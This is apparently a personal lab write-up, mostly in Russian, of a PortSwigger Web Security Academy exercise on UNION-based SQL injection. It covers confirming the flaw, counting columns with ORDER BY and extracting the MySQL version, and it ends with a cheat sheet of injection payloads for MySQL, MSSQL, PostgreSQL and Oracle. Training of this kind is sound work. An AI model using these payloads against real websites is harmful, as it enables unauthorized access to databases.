# SQL Injection — Querying DB Type and Version (MySQL/MSSQL)

**Platform:** PortSwigger WSA | **Category:** Web / SQLi | **Difficulty:** Practitioner | **Date:** 2026-04-26 | **Status:** ✅

---

## Target
- **Host:** `0a6600a00317c9cf80e7e9320014008d.web-security-academy.net`
- **Уязвимость:** SQL Injection (UNION-based) в параметре `category`

---

## Суть

Магазин фильтрует товары по категории через GET-параметр `?category=`. Значение вставляется в SQL без проверки. Через UNION SELECT вытащили версию БД с помощью системной переменной `@@version`. Лаб засчитан сразу после вывода версии на страницу.

---

## Разведка

### Что нашли
- Параметр `?category=Gifts'` → 500, инъекция подтверждена
- `ORDER BY 2` → 200, `ORDER BY 3` → 500 — два столбца в запросе

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/filter?category=` | GET | Фильтрация товаров, уязвимый параметр |

---

## Эксплуатация

**1.** Проверили инъекцию — одинарная кавычка даёт 500

**2.** Нашли число колонок через `ORDER BY` — их 2

**3.** Подобрали UNION SELECT с `@@version` — переменная работает в MySQL и MSSQL

### Итоговый пейлоад
```
GET /filter?category=Gifts' UNION SELECT @@version,NULL-- -
```

**Ответ:** `8.0.42-0ubuntu0.20.04.1` — MySQL

---

## Лут

| Что | Значение |
|-----|----------|
| DB type | MySQL |
| DB version | `8.0.42-0ubuntu0.20.04.1` |

---

## Вывод

- `@@version` работает и в MySQL, и в MSSQL — удобная переменная для определения типа БД
- Комментарий `-- -` (с пробелом и дефисом) нужен для MySQL, иначе не отработает
- Число колонок ищем через `ORDER BY N` — увеличиваем пока не 500, предыдущее значение и есть ответ

---

## Пейлоады на будущее

```sql
-- Число колонок
' ORDER BY 1--
' ORDER BY 2--   ← 500 = N-1 колонок

-- Версия БД
' UNION SELECT @@version,NULL-- -      MySQL / MSSQL
' UNION SELECT version(),NULL--        PostgreSQL
' UNION SELECT banner,NULL FROM v$version--   Oracle

-- Комментарии
MySQL      →  -- -  или  #
PostgreSQL →  --
MSSQL      →  --
Oracle     →  --
```

---

## References
- https://portswigger.net/web-security/sql-injection/examining-the-database
